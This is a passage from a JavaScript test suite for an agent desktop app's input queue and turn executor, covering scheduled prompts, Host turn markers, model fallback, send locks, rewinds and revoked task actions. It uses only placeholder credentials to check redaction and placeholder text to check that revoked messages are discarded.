  } });
  try {
    const preparation = h.queue.preparePiSkillRuntime('s', dir);
    const denied = assert.rejects(preparation, { code: 'PRECONDITION_FAILED', message: '[PRECONDITION_FAILED] profile is held' });
    await reading;
    h.queue.holdForDesktop('profile is held');
    resume();
    await denied;
    assert.equal(h.maker.getSession('s'), null);
    assert.deepEqual(h.persisted, []);
  } finally { await h.queue.dispose(); }
});

const waitFor = async (check) => {
  for (let attempt = 0; attempt < 200; attempt += 1) {
    if (check()) return;
    await new Promise((resolve) => setTimeout(resolve, 5));
  }
  throw new Error('condition not reached');
};

test('task action facts follow accepted input and the live permission generation', async () => {
  const h = createHarness();
  try {
    await h.queue.enqueue('s', { clientId: 'accepted', text: 'owner input' });
    await waitFor(() => h.maker.sessions.get('s')?.sent.length === 1);
    const session = h.maker.sessions.get('s');
    Object.assign(session, { instanceId: 'instance', workDir: '/tmp', isTurnRunning: () => true });
    let permission = { mode: 'ask', generation: 1 };
    Object.defineProperty(session, 'stablePermissionModeState', { get: () => permission });
    const active = h.queue.taskActionInput('s');
    assert.equal(active.ownerInput, true);
    assert.equal(active.automatic, false);
    assert.equal(JSON.parse(active.key).input.clientId, 'accepted');
    assert.equal(active.permission.isCurrent(), true);
    await h.queue.enqueue('s', { clientId: 'later', text: 'pending input' });
    assert.equal(h.queue.taskActionInput('s').key, active.key);
    permission = { mode: 'plan', generation: 2 };
    assert.equal(active.permission.isCurrent(), false);
    assert.equal(h.queue.taskActionInput('s').permission.permissionMode, 'plan');
  } finally { await h.queue.dispose(); }
});

test('a direct Host turn persists its reply before queued client input starts', async () => {
  let starts = 0;
  const h = createHarness({ markStarted: async () => { starts++; } });
  try {
    const session = await h.maker.createSession({ id: 'scheduled', agentKind: 'claude-code',
      workingDir: '/tmp', model: 'stored-model', providerId: 'xd' });
    session.agentKind = 'claude-code';
    h.queue.wireHostSession(session);
    h.queue.wireHostSession(session);
    await h.queue.beginHostTurn('scheduled');
    await h.queue.beginHostTurn('scheduled');
    assert.equal(starts, 1, 'registering the same accepted turn is idempotent');
    await h.queue.enqueue('scheduled', { clientId: 'client-next', text: 'next input' });
    assert.equal(session.sent.length, 0);
    session.emit({ type: 'text', data: { text: 'Scheduled reply', isFinal: true }, agentMeta: { uuid: 'scheduled-reply' } });
    session.emit({ type: 'done', data: {} });
    await waitFor(() => session.sent.length === 1);
    assert.equal(h.persisted.filter(row => row.role === 'assistant').length, 1);
    assert.equal(h.persisted.find(row => row.role === 'assistant').content, 'Scheduled reply');
    assert.equal(session.sent[0], 'next input');
    assert.equal(h.persisted.find(row => row.clientId === 'client-next').role, 'user');
  } finally { await h.queue.dispose(); }
});

test('stopping a direct Host turn drains its pending start marker', async () => {
  const maker = createFakeMaker();
  const session = await maker.createSession({ id: 'scheduled', agentKind: 'claude-code' });
  const order = [];
  let release;
  const gate = new Promise(resolve => { release = resolve; });
  session.abort = async () => { order.push('aborted'); };
  ensureUnitOwner();
  const executor = createTurnExecutor({ getMaker: () => maker, assertCurrent() {}, isCurrent: () => true,
    isStoppingRuntime: () => false, hub: { publish() {} }, persistMessage: async () => {},
    onPersistenceError: error => { throw error; }, onTerminal() {},
    markStarted: async () => { await gate; order.push('started'); },
    markEnded: async () => { order.push('ended'); } });
  const started = executor.beginHostTurn('scheduled');
  const stopped = executor.abort('scheduled');
  release();
  await Promise.all([started, stopped]);
  assert.deepEqual(order, ['started', 'aborted', 'ended']);
  await executor.close('scheduled');
});

test('an undispatched Goal turn settles its start marker after the caller disconnects', async () => {
  const maker = createFakeMaker();
  await maker.createSession({ id: 'goal', agentKind: 'claude-code' });
  const markers = [];
  ensureUnitOwner();
  const executor = createTurnExecutor({ getMaker: () => maker, assertCurrent() {}, isCurrent: () => true,
    isStoppingRuntime: () => false, hub: { publish() {} }, persistMessage: async () => {},
    onPersistenceError: error => { throw error; }, onTerminal() {},
    markStarted: async () => { markers.push('started'); },
    markEnded: async (_id, _endedAt, assertMarker) => { assertMarker(); markers.push('ended'); } });
  const caller = new AbortController();
  const abandon = await executor.beginHostTurn('goal', () => caller.signal.throwIfAborted(), () => {});
  caller.abort();
  await abandon();
  assert.deepEqual(markers, ['started', 'ended']);
  await executor.close('goal');
});

for (const writerLocked of [false, true]) {
  const reason = writerLocked ? 'start marker hits SQLite writer lock' : 'undispatched reservation is cancelled';
  test(`IM turn keeps late background history and writes no end marker when ${reason}`, async t => {
    ensureUnitOwner();
    const maker = createFakeMaker();
    const id = 'undispatched-im';
    const session = await maker.createSession({ id, agentKind: 'codex' });
    const history = [];
    let endWrites = 0;
    let releases = 0;
    const executor = createTurnExecutor({
      getMaker: () => maker, assertCurrent() {}, isCurrent: () => true, isStoppingRuntime: () => false,
      hub: { publish() {} }, persistMessage: async (_id, row) => { history.push(row); return row; },
      onPersistenceError: (_id, error) => { throw new Error(error); }, onTerminal() {},
      async markStarted(_id, _check, _markerWritten, _deferMarker, failOnWriterLock) {
        assert.equal(failOnWriterLock, writerLocked);
        session.emit({ type: 'tool_use', turnScope: 'background',
          data: { toolUseId: 'child', toolName: 'collab:spawnAgent', input: {} } });
        if (writerLocked) throw Object.assign(new Error('synthetic writer lock'), { code: 'SQLITE_BUSY' });
      },
      async markEnded() { endWrites++; }, onImReservationReleased() { releases++; },
    });
    let closed = false;
    t.after(() => { if (!closed) return executor.close(id); });
    const started = executor.beginHostTurn(id, () => {}, undefined, undefined, () => {}, writerLocked);
    if (writerLocked) await assert.rejects(started, { code: 'SQLITE_BUSY' });
    else await (await started)();
    assert.equal(executor.isRunning(id), false);
    assert.equal(executor.isSettling(id), false);
    assert.equal(releases, writerLocked ? 0 : 1);
    session.emit({ type: 'done', data: {} });
    session.emit({ type: 'tool_result_full', turnScope: 'background',
      data: { toolUseId: 'child', fullText: 'complete background output' } });
    session.emit({ type: 'tool_result', turnScope: 'background',
      data: { toolUseIds: ['child'], summary: 'background summary' } });
    await executor.close(id);
    closed = true;
    assert.equal(endWrites, 0);
    assert.deepEqual(history.filter(row => row.role === 'tool_result').map(row => row.content), ['complete background output']);
  });
}

test('Host turn status pushes carry an opaque host runtime and the turn sequence', async t => {
  const h = createHarness();
  t.after(() => h.queue.dispose());
  const session = await h.maker.createSession({ id: 'turn-id', agentKind: 'codex', workingDir: '/tmp' });
  session.generation = 1;
  h.queue.wireHostSession(session);
  await h.queue.beginHostTurn(session.id);
  const identity = { sessionInstanceId: 'fixture-instance', sessionTurnGeneration: session.generation };
  session.emit({ type: 'status', data: { isRunning: true, outputTokens: 4 }, ...identity });
  session.emit({ type: 'status', data: { isRunning: true }, ...identity, turnScope: 'background' });
  const [foreground, background] = h.events.filter(item => item.type === 'status');
  assert.match(foreground.event.hostTurn.runtime, /^[A-Za-z0-9_-]{1,64}$/);
  assert.equal(foreground.event.hostTurn.seq, session.generation);
  assert.deepEqual(foreground.event.hostTurn, redactEventForRenderer({ type: 'done', data: {}, ...identity }).hostTurn);
  assert.equal(background?.event.hostTurn, undefined);
  assert.equal(JSON.stringify(h.events).includes('fixture-instance'), false);
});

for (const terminal of ['done', 'error', 'stop']) {
  test(`a direct Host turn ending with ${terminal} does not settle an unstarted Git baseline`, async t => {
    const calls = [];
    const h = createHarness({ getGitSnapshot: () => ({
      onTurnStart() { calls.push('start'); }, onTurnAbort() { calls.push('abort'); },
      onTurnEnd() { calls.push('end'); }, onSessionClosed() {},
    }) });
    t.after(() => h.queue.dispose());
    const session = await h.maker.createSession({ id: `direct-${terminal}`, agentKind: 'codex', workingDir: '/tmp' });
    h.queue.wireHostSession(session);
    await h.queue.beginHostTurn(session.id);
    const event = { type: 'tool_use', sessionTurnGeneration: session.generation,
      sessionInstanceId: session.instanceId, data: { toolUseId: 'browser', toolName: 'mcp__cindy_browser__call_tool',
        input: { name: 'browser', args: { proxyServer: 'http://fixture-user:fixture-pass@proxy.test' } } } };
    session.emit(event);
    const published = h.events.find(item => item.type === 'tool_use');
    assert.deepEqual(published.event, redactEventForRenderer(event));
    assert.equal('sessionTurnGeneration' in published, false);
    assert.equal(JSON.stringify(published).includes('fixture-pass'), false);
    if (terminal === 'stop') await h.queue.stop(session.id);
    else session.emit({ type: terminal, data: terminal === 'error' ? { message: 'failed', isTerminal: true } : {} });
    await waitFor(() => !h.queue.projection(session.id).turnInProgress);
    assert.deepEqual(calls, []);
  });
}

test('a direct Host terminal cannot take a preceding user turn baseline whose snapshot is still settling', async t => {
  const calls = [];
  let baseline;
  let completeSnapshot;
  const snapshotPending = new Promise(resolve => { completeSnapshot = resolve; });
  const h = createHarness({ getGitSnapshot: () => ({
    onTurnStart(id) { baseline = id; calls.push('start'); },
    onTurnAbort() { baseline = undefined; calls.push('abort'); },
    async onTurnEnd() { calls.push('end'); await snapshotPending; baseline = undefined; },
    onSessionClosed() {},
  }) });
  t.after(async () => { completeSnapshot(); await h.queue.dispose(); });
  await enqueue(h, 'snapshot-pending', { clientId: 'ordinary', text: 'edit' });
  const session = h.maker.getSession('snapshot-pending');
  session.emit({ type: 'done', data: {} });
  await waitFor(() => !h.queue.projection(session.id).turnInProgress);
  await h.queue.beginHostTurn(session.id);
  session.emit({ type: 'error', data: { message: 'direct failed', isTerminal: true } });
  session.emit({ type: 'done', data: {} });
  await waitFor(() => !h.queue.projection(session.id).turnInProgress);
  assert.deepEqual(calls, ['start', 'end']);
  assert.equal(baseline, session.id);
});

const scheduledInput = (overrides = {}) => ({ sessionId: 'scheduled-task',
  text: 'scheduled input', persistedContent: 'stored schedule prompt',
  origin: { kind: 'scheduler', scheduleId: 'schedule', scheduleName: 'Fixture', runId: 'run' },
  onAccepted() {}, ...overrides });

test('scheduler cleanup distinguishes restore-pending from accepted input', async t => {
  t = lifoCleanup(t);
  let available = false;
  const h = createHarness({ loadQueueSnapshot: async () => {
    if (!available) throw new Error('snapshot unavailable');
    return [];
  } });
  t.after(() => h.queue.dispose());
  const bridge = h.queue.schedulerQueue();
  assert.equal(bridge.isSessionBusy('empty'), true);
  assert.equal(bridge.hasPendingInput('empty'), false);
  await assert.rejects(bridge.ensureQueueRestored('empty'), /snapshot unavailable/);
  assert.equal(bridge.hasPendingInput('empty'), false);
  available = true;
  assert.equal(await bridge.ensureQueueRestored('empty'), true);
  assert.equal(bridge.hasPendingInput('empty'), false);
});

test('a task a desktop moved to another computer takes no input and starts no turn on the Host', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  await enqueue(h, 'moved-input', { clientId: 'running', text: 'before the move' });
  await h.queue.enqueue('moved-input', { clientId: 'queued', text: 'queued before the move' });
  const record = ownerScopedPath('task-copies', 'records', 'moved-input.json');
  mkdirSync(path.dirname(record), { recursive: true });
  writeFileSync(record, JSON.stringify({ kind: 'outgoing', id: 'move-1', sessionId: 'moved-input',
    targetDeviceId: 'other-computer', targetSessionId: 'move-1', stage: 'complete', move: true, workingDir: '/tmp' }));
  t.after(() => rmSync(record, { force: true }));
  const moved = /TASK_MOVED: .*other-computer::move-1/;
  await assert.rejects(h.queue.enqueue('moved-input', { clientId: 'new', text: 'still here?' }), moved);
  await assert.rejects(h.queue.steer('moved-input', { clientId: 'steer', text: 'and this?' }), moved);
  assert.equal(h.persisted.some(row => row.clientId === 'new' || row.clientId === 'steer'), false);
  h.maker.getSession('moved-input').emit({ type: 'done' });
  await waitFor(() => h.queue.projection('moved-input')?.error || h.maker.getSession('moved-input').sent.length > 1);
  assert.deepEqual(h.maker.getSession('moved-input').sent, ['before the move']);
  assert.match(h.queue.projection('moved-input').error, moved);
  await assert.rejects(h.queue.beginHostTurn('moved-input'), moved);
});

test('scheduled input waits behind user input, deduplicates and retains its origin through dispatch', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  await enqueue(h, 'scheduled-task', { clientId: 'user', text: 'user input' });
  const bridge = h.queue.schedulerQueue();
  let accepted = 0;
  const queued = [];
  const request = scheduledInput({ onQueuedPermissions: modes => queued.push(modes), onAccepted: modes => {
    assert.deepEqual(modes, { permissionMode: 'ask', planMode: false }); accepted++;
  } });
  const result = await bridge.enqueuePrompt(request);
  assert.ok(result.clientId);
  assert.equal(bridge.hasQueuedPrompt('scheduled-task', 'schedule'), true);
  assert.equal(bridge.hasPendingInput('scheduled-task'), true);
  assert.deepEqual(await bridge.enqueuePrompt(request), { duplicate: true });
  assert.deepEqual(queued, [{ permissionMode: 'ask', planMode: false }]);
  assert.equal(accepted, 0);
  h.maker.getSession('scheduled-task').emit({ type: 'done' });
  await waitFor(() => h.maker.getSession('scheduled-task').sent.length === 2);
  assert.equal(accepted, 1);
  assert.deepEqual(h.maker.getSession('scheduled-task').sendOptions[1].origin, request.origin);
  assert.deepEqual(h.persisted.find(row => row.clientId === result.clientId)?.agentMeta?.origin, request.origin);
});

const startupRow = { agentKind: 'claude-code', model: 'stored-model', providerId: 'xd', permissionMode: 'ask', workingDir: '/tmp' };

test('a startup continuation is queued only while its batch is current and is sent once', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  const id = 'startup-task';
  await h.queue.ensureQueueRestored(id);
  const ports = startupResumeQueuePorts(h.queue);
  assert.equal(await ports.enqueue(id, startupContinueQueuedItem(startupRow, 'stale'), () => false), false);
  assert.equal(h.queue.projection(id)?.pendingQueue?.length ?? 0, 0);
  let checks = 0;
  assert.equal(await ports.enqueue(id, startupContinueQueuedItem(startupRow, 'current'), () => { checks += 1; return true; }), true);
  assert.ok(checks >= 1);
  await waitFor(() => h.maker.getSession(id)?.sent.length === 1);
  assert.equal(h.maker.getSession(id).sent.length, 1);
});

test('a startup continuation superseded behind another command never enters the queue', { timeout: 10_000 }, async t => {
  t = lifoCleanup(t);
  const h = createHarness();
  t.after(() => h.queue.dispose());
  const id = 'startup-task';
  const entered = Promise.withResolvers();
  const release = Promise.withResolvers();
  const busy = h.queue.enqueueDurableWrite(id, 'hold task command', async () => {
    entered.resolve();
    await release.promise;
  });
  await entered.promise;
  let current = true;
  const pending = startupResumeQueuePorts(h.queue).enqueue(id, startupContinueQueuedItem(startupRow, 'superseded'), () => current);
  current = false;
  release.resolve();
  await busy;
  assert.equal(await pending, false);
  assert.equal(h.queue.projection(id)?.pendingQueue?.length ?? 0, 0);
  assert.deepEqual(h.maker.getSession(id)?.sent ?? [], []);
});

test('a startup scheduled continuation keeps its run origin, accepts once and releases the run when superseded', async t => {
  t = lifoCleanup(t);
  const requests = [];
  const h = createHarness({
    resumeInterruptedScheduleRun: async (id, enqueuePrompt) => {
      const accepted = [];
      const request = scheduledInput({ sessionId: id, onAccepted: modes => accepted.push(modes) });
      requests.push({ request, accepted });
      return { completion: enqueuePrompt(request) };
    },
  });
  t.after(() => h.queue.dispose());
  const bridge = h.queue.schedulerQueue();
  await h.queue.ensureQueueRestored('scheduled-task');
  const sent = await h.queue.resumeStartupScheduledContinuation('scheduled-task', startupContinueQueuedItem(startupRow, 'scheduled-continue'), () => true,
    async item => { if (!(await h.queue.enqueueStartupContinuation('scheduled-task', item, () => true))) throw new Error('refused'); });
  await sent.completion;
  await waitFor(() => h.maker.getSession('scheduled-task')?.sent.length === 1);
  assert.deepEqual(h.maker.getSession('scheduled-task').sent, [
    `${CONTINUE_AFTER_APP_EXIT_PROMPT}\n\n---\n${INTERRUPTED_TOOL_RESULT_GUIDANCE}`,
  ]);
  assert.deepEqual(h.maker.getSession('scheduled-task').sendOptions[0].origin, requests[0].request.origin);
  await waitFor(() => requests[0].accepted.length === 1);
  assert.deepEqual(requests[0].accepted, [{ permissionMode: 'ask', planMode: false }]);

  await h.queue.ensureQueueRestored('superseded-task');
  const refused = await h.queue.resumeStartupScheduledContinuation('superseded-task', startupContinueQueuedItem(startupRow, 'superseded-continue'), () => false,
    async () => { throw new Error('must not enqueue'); });
  await assert.rejects(refused.completion, /superseded/);
  assert.equal(bridge.isPromptTracked('superseded-task', 'superseded-continue'), false);
  assert.equal(h.maker.getSession('superseded-task')?.sent.length ?? 0, 0);
});

test('removing a scheduled queue row notifies the runner once and never starts that input', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  await enqueue(h, 'scheduled-task', { clientId: 'user', text: 'user input' });
  let discarded = 0; let accepted = 0;
  const bridge = h.queue.schedulerQueue();
  const result = await bridge.enqueuePrompt(scheduledInput({
    onDiscarded: () => discarded++, onAccepted: () => accepted++,
  }));
  bridge.removeQueuedPrompt('scheduled-task', result.clientId);
  bridge.removeQueuedPrompt('scheduled-task', result.clientId);
  h.maker.getSession('scheduled-task').emit({ type: 'done' });
  await waitFor(() => !h.queue.isTurnRunning('scheduled-task'));
  assert.equal(discarded, 1); assert.equal(accepted, 0);
  assert.equal(h.maker.getSession('scheduled-task').sent.length, 1);
  assert.equal(h.persisted.some(row => row.clientId === result.clientId), false);
});

for (const models of [['primary', 'pi-a'], ['primary', 'pi-a', 'pi-b']]) {
  test(`scheduled model group re-prepares the original Host input across ${models.join(' → ')}`, async t => {
    t = lifoCleanup(t);
    const { AgentStartupStoppedError, AppServerResponseError } = await import('@cindy/maker-core');
    const prepared = [];
    let accepted = 0;
    let switched = 0;
    let engine = 'codex';
    const h = createHarness({
      readSession: async id => ({ id, status: 'active', agentKind: engine, model: models[switched],
        workingDir: os.tmpdir(), permissionMode: 'ask', planModeEnabled: false }),
      readModelGroupAutoSwitchMode: async () => 'enabled',
      maybeApplySessionRuntimeFallback: async () => {
        switched++;
        engine = 'pi';
        return { session: null, outcome: 'switched' };
      },
    });
    t.after(() => h.queue.dispose());
    const create = h.maker.createSession.bind(h.maker);
    h.maker.createSession = async opts => {
      if (engine === 'codex') {
        const rpc = new AppServerResponseError('thread/start', { code: -32000, message: 'model_not_found: unavailable' });
        throw new AgentStartupStoppedError(new Error(rpc.message, { cause: rpc }));
      }
      if (switched < models.length - 1) throw new AgentStartupStoppedError(new Error('Pi startup failed: model unavailable'));
      return create(opts);
    };
    const bridge = h.queue.schedulerQueue();
    const result = await bridge.enqueuePrompt(scheduledInput({
      onPreparing: async () => { prepared.push([engine, models[switched]]); },
      onAccepted: () => { accepted++; },
    }));
    await waitFor(() => {
      const projection = h.queue.projection('scheduled-task');
      return accepted === 1 || (projection?.error && !projection.autoResumePending);
    });
    assert.equal(switched, models.length - 1);
    assert.deepEqual(prepared, models.map((model, i) => [i === 0 ? 'codex' : 'pi', model]));
    assert.equal(accepted, 1);
    assert.deepEqual(h.maker.getSession('scheduled-task').sent, ['scheduled input']);
    assert.equal(h.persisted.filter(row => row.clientId === result.clientId && row.role === 'user').length, 1);
    assert.equal(h.maker.getSession('scheduled-task').agentKind, 'pi');
    assert.equal(bridge.modelFallbackAllowed('scheduled-task', { clientId: result.clientId, origin: scheduledInput().origin }), false);
  });
}

for (const outcome of ['exhausted', 'failed']) {
  test(`scheduled Host settles a Codex model rejection when fallback is ${outcome}`, async t => {
    t = lifoCleanup(t);
    const { AgentStartupStoppedError, AppServerResponseError } = await import('@cindy/maker-core');
    const h = createHarness({
      readSession: async id => ({ id, status: 'active', agentKind: 'codex',
        model: 'primary', workingDir: os.tmpdir(), permissionMode: 'ask', planModeEnabled: false }),
      readModelGroupAutoSwitchMode: async () => 'enabled',
      maybeApplySessionRuntimeFallback: async () => ({ session: null, outcome }),
    });
    t.after(() => h.queue.dispose());
    const message = 'unexpected status 404 Not Found: {"error":{"code":"model_not_found"}}';
    let attempts = 0;
    const failures = [];
    h.maker.createSession = async () => {
      attempts++;
      const rpc = new AppServerResponseError('thread/start', { code: -32000, message });
      throw new AgentStartupStoppedError(new Error(rpc.message, { cause: rpc }));
    };
    const bridge = h.queue.schedulerQueue();
    const result = await bridge.enqueuePrompt(scheduledInput({
      onAccepted: () => assert.fail('startup rejection reached acceptance'),
      onPersistedFailure: (reason, recovering) => failures.push({ reason, recovering }),
    }));
    await waitFor(() => failures.length > 0 && !bridge.isPromptTracked('scheduled-task', result.clientId));
    assert.equal(attempts, 1);
    assert.equal(failures.length, 1);
    assert.ok(failures[0].reason.includes(message));
    assert.equal(failures[0].recovering, false);
    assert.equal(bridge.isPromptTracked('scheduled-task', result.clientId), false);
    assert.equal(h.queue.projection('scheduled-task').pendingQueue.length, 0);
    assert.equal(h.persisted.some(row => row.clientId === result.clientId), false);
  });
}

for (const explicitModelRoute of [false, true]) {
  test(`scheduled Host settles a terminal Codex startup rejection (fixed route: ${explicitModelRoute})`, async t => {
    t = lifoCleanup(t);
    const { AgentStartupStoppedError, AppServerResponseError } = await import('@cindy/maker-core');
    const h = createHarness({ readSession: async id => ({ id, status: 'active', agentKind: 'codex',
      model: 'primary', workingDir: os.tmpdir(), permissionMode: 'ask' }) });
    t.after(() => h.queue.dispose());
    const code = explicitModelRoute ? 'model_not_found' : 'not_found';
    const message = `unexpected status 404 Not Found: {"error":{"code":"${code}"}}, request id: fixture`;
    let attempts = 0;
    const failures = [];
    h.maker.createSession = async () => {
      attempts++;
      const rpc = new AppServerResponseError('thread/resume', { code: -32000, message });
      throw new AgentStartupStoppedError(new Error(rpc.message, { cause: rpc }));
    };
    const bridge = h.queue.schedulerQueue();
    const result = await bridge.enqueuePrompt(scheduledInput({
      explicitModelRoute,
      onAccepted: () => assert.fail('startup rejection reached acceptance'),
      onPersistedFailure: (reason, recovering) => failures.push({ reason, recovering }),
    }));
    await waitFor(() => failures.length > 0);
    assert.equal(attempts, 1);
    assert.equal(failures.length, 1);
    assert.ok(failures[0].reason.includes(message));
    assert.equal(failures[0].recovering, false);
    assert.equal(bridge.isPromptTracked('scheduled-task', result.clientId), false);
    assert.equal(h.persisted.some(row => row.clientId === result.clientId), false);
  });
}

test('scheduler preparation failure reaches the runner before any model or user-row write', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  let failure;
  const result = await h.queue.schedulerQueue().enqueuePrompt(scheduledInput({
    onPreparing: async () => { throw new Error('route changed'); },
    onPreparationFailed: error => { failure = error; },
  }));
  await waitFor(() => failure && !h.queue.schedulerQueue().isPromptTracked('scheduled-task', result.clientId));
  assert.equal(failure?.message, 'route changed');
  assert.equal(h.persisted.some(row => row.clientId === result.clientId), false);
  assert.equal(h.maker.getSession('scheduled-task'), null);
});

test('a queued automation prepares its model under the send lock, after a message that got there first', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  const id = 'scheduled-task';
  await enqueue(h, id, { clientId: 'warm-up', text: 'warm up' });
  await waitFor(() => h.maker.getSession(id)?.sent.length === 1);
  const session = h.maker.getSession(id);
  await session.emit({ type: 'done' });
  await waitFor(() => !h.queue.isTurnRunning(id));
  const release = await acquireSendToSessionLock(id);
  const holder = sendToSessionLocks.get(id);
  const prepared = [];
  let accepted = 0;
  await h.queue.schedulerQueue().enqueuePrompt(scheduledInput({
    onPreparing: async () => { prepared.push(isSendToSessionLockHeldByCurrentCall(id)); },
    onAccepted: () => { accepted++; },
  }));
  await waitFor(() => sendToSessionLocks.get(id) !== holder);
  assert.deepEqual(prepared, [], 'the model is not switched while another send holds the task');
  const idle = session.isTurnRunning;
  const checked = Promise.withResolvers();
  session.isTurnRunning = () => { if (isSendToSessionLockHeldByCurrentCall(id)) checked.resolve(); return true; };
  release();
  await checked.promise;
  await waitFor(() => !sendToSessionLocks.has(id));
  assert.deepEqual([prepared, accepted], [[], 0], 'a reply that started first keeps its model');
  session.isTurnRunning = idle;
  await waitFor(() => accepted === 1);
  assert.deepEqual(prepared, [true]);
  assert.deepEqual(session.sent, ['warm up', 'scheduled input']);
});

test('stopping a queued automation while it waits for the send lock leaves the model alone until it is retried', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  const id = 'scheduled-task';
  const release = await acquireSendToSessionLock(id);
  const holder = sendToSessionLocks.get(id);
  let prepared = 0;
  let accepted = 0;
  await h.queue.schedulerQueue().enqueuePrompt(scheduledInput({
    onPreparing: async () => { prepared++; },
    onAccepted: () => { accepted++; },
  }));
  await waitFor(() => sendToSessionLocks.get(id) !== holder);
  const stopped = h.queue.stop(id, { keepQueue: true, pauseQueue: true });
  release();
  await stopped;
  await waitFor(() => h.queue.projection(id).recovery?.kind === 'queue-head');
  assert.deepEqual([prepared, accepted], [0, 0]);
  await h.queue.retryLastError(id);
  await waitFor(() => accepted === 1);
  assert.equal(prepared, 1);
  assert.deepEqual(h.maker.getSession(id).sent, ['scheduled input']);
});

test('a rewind stops the running turn, holds queued input while it works and leaves it paused', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  const id = 'rewound-task';
  await h.queue.enqueue(id, { clientId: 'running', text: 'running' });
  await waitFor(() => h.maker.getSession(id)?.sent.length === 1);
  await h.queue.enqueue(id, { clientId: 'waiting', text: 'waiting' });
  const session = h.maker.getSession(id);
  const history = h.queue.historyExecutor();
  await assert.rejects(history.withInputStopped(id, () => { throw new Error('caller retired'); }, async () => assert.fail()), /caller retired/);
  assert.equal(session.isTurnRunning(), true);
  const result = await history.withInputStopped(id, () => {}, async () => {
    assert.deepEqual([session.isTurnRunning(), h.queue.isTurnRunning(id), h.queue.isRewindActive(id)], [false, false, true]);
    await assert.rejects(history.withInputStopped(id, () => {}, async () => assert.fail()), { code: 'SESSION_RUNNING' });
    await h.queue.resume(id);
    await settle();
    assert.deepEqual(session.sent, ['running']);
    return 'rewound';
  });
  assert.equal(result, 'rewound');
  const { queuePaused, pendingQueue } = h.queue.projection(id);
  assert.deepEqual([h.queue.isRewindActive(id), queuePaused, pendingQueue.map(item => item.clientId)], [false, true, ['waiting']]);
  assert.deepEqual(session.sent, ['running']);
  await h.queue.resume(id);
  await waitFor(() => session.sent.length === 2);
});

test('a cancelled scheduler acceptance rolls back before vendor dispatch', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  let rollback = 0;
  const result = await h.queue.schedulerQueue().enqueuePrompt(scheduledInput({
    onAccepted: () => { throw new AcceptedCallbackDispatchCancelled('schedule paused'); },
    onAcceptedRollback: () => { rollback++; },
  }));
  await waitFor(() => rollback === 1);
  assert.equal(h.persisted.some(row => row.clientId === result.clientId), true);
  assert.equal(h.maker.getSession('scheduled-task').sent.length, 0);
});

test('persisted scheduler snapshot failure reaches its run with the original error', async t => {
  t = lifoCleanup(t);
  const message = 'Snapshot operation deadline exceeded';
  const h = createHarness({ getGitSnapshot: () => ({
    onTurnStart() { throw new Error(message); }, onTurnAbort() {}, onTurnEnd() {}, onSessionClosed() {},
  }) });
  t.after(() => h.queue.dispose());
  let failure;
  const bridge = h.queue.schedulerQueue();
  const result = await bridge.enqueuePrompt(scheduledInput({
    onPersistedFailure: (error, recovering) => { failure = { error, recovering }; },
    onAccepted() { assert.fail('snapshot failed before acceptance'); },
  }));
  await waitFor(() => failure);
  assert.deepEqual(failure, { error: message, recovering: false });
  assert.equal(h.persisted.some(row => row.clientId === result.clientId), true);
  assert.equal(bridge.isPromptTracked('scheduled-task', result.clientId), false);
  assert.equal(h.queue.projection('scheduled-task').autoResumePending, undefined);
  assert.equal(h.maker.getSession('scheduled-task').sent.length, 0);
});

test('an outgoing scheduler cannot restore queues after its input runtime is disposed', async t => {
  t = lifoCleanup(t);
  let restored = 0;
  const h = createHarness({ loadQueueSnapshot: async () => { restored++; return []; } });
  t.after(() => h.queue.dispose());
  const previous = h.queue.schedulerQueue();
  await previous.ensureQueueRestored('old-owner-task');
  await h.queue.dispose();
  const before = restored;
  assert.throws(() => previous.hasPendingInput('new-owner-task'), /owner changed|closed/);
  await assert.rejects(previous.ensureQueueRestored('new-owner-task'), /session is closed/);
  assert.equal(restored, before, 'closed scheduler must not read the next account database');
});

for (const blockedRead of [1, 2]) {
  test(`stop during scheduler admission read ${blockedRead} prevents late enqueue`, async t => {
    t = lifoCleanup(t);
    let release, entered;
    const gate = new Promise(resolve => { release = resolve; });
    const reading = new Promise(resolve => { entered = resolve; });
    let reads = 0;
    const h = createHarness({ readSession: async id => {
      if (++reads === blockedRead) { entered(); await gate; }
      return { id, status: 'active', agentKind: 'claude-code', model: 'stored-model', workingDir: '/tmp' };
    } });
    t.after(() => h.queue.dispose());
    const pending = h.queue.schedulerQueue().enqueuePrompt(scheduledInput());
    await reading;
    const rejected = assert.rejects(pending, /input cancelled before acceptance/);
    const stopping = h.queue.stop('scheduled-task', { keepQueue: false, pauseQueue: false });
    release();
    await rejected;
    await stopping;
    assert.equal(h.queue.projection('scheduled-task').pendingQueue.length, 0);
    assert.equal(h.maker.getSession('scheduled-task'), null);
    assert.equal(h.persisted.length, 0);
  });
}

test('a queued App message loses authority before dispatch when its view is revoked', async () => {
  const owner = {};
  const h = createHarness({ getOwner: () => owner, loadClearBoundary: async () => null });
  await enqueue(h, 'app-task', { clientId: 'first', text: 'keep running' });
  let current = true;
  await h.queue.sendAppMessage('app-task', { serverId: 'test', tool: { name: 'test' } },
    [{ type: 'text', text: '/unsafe-command' }], async () => { if (!current) throw new Error('MCP_APP_CARD_UNAVAILABLE'); });
  assert.equal(h.queue.projection('app-task').pendingQueue.length, 1);
  current = false;
  h.maker.getSession('app-task').emit({ type: 'done' });
  await waitFor(() => h.queue.projection('app-task').pendingQueue.length === 0);
  assert.equal(h.maker.getSession('app-task').sent.length, 1);
  assert.equal(h.persisted.some(row => row.clientId.startsWith('mcp-app-message:')), false);
  await h.queue.dispose();
});

test('a remote task handoff expires while queued and is discarded before execution', async t => {
  const h = createHarness();
  t.after(() => h.queue.dispose());
  await enqueue(h, 'handoff-task', { clientId: 'first', text: 'keep running' });
  let revoked = false;
  let settled = false;
  const guard = Object.assign(async () => {
    if (revoked) throw new Error('TASK_ACTION_AUTHORIZATION_EXPIRED');
  }, { onSettled: async () => { settled = true; } });
  const clientId = 'remote-task-action:revoked-while-queued';
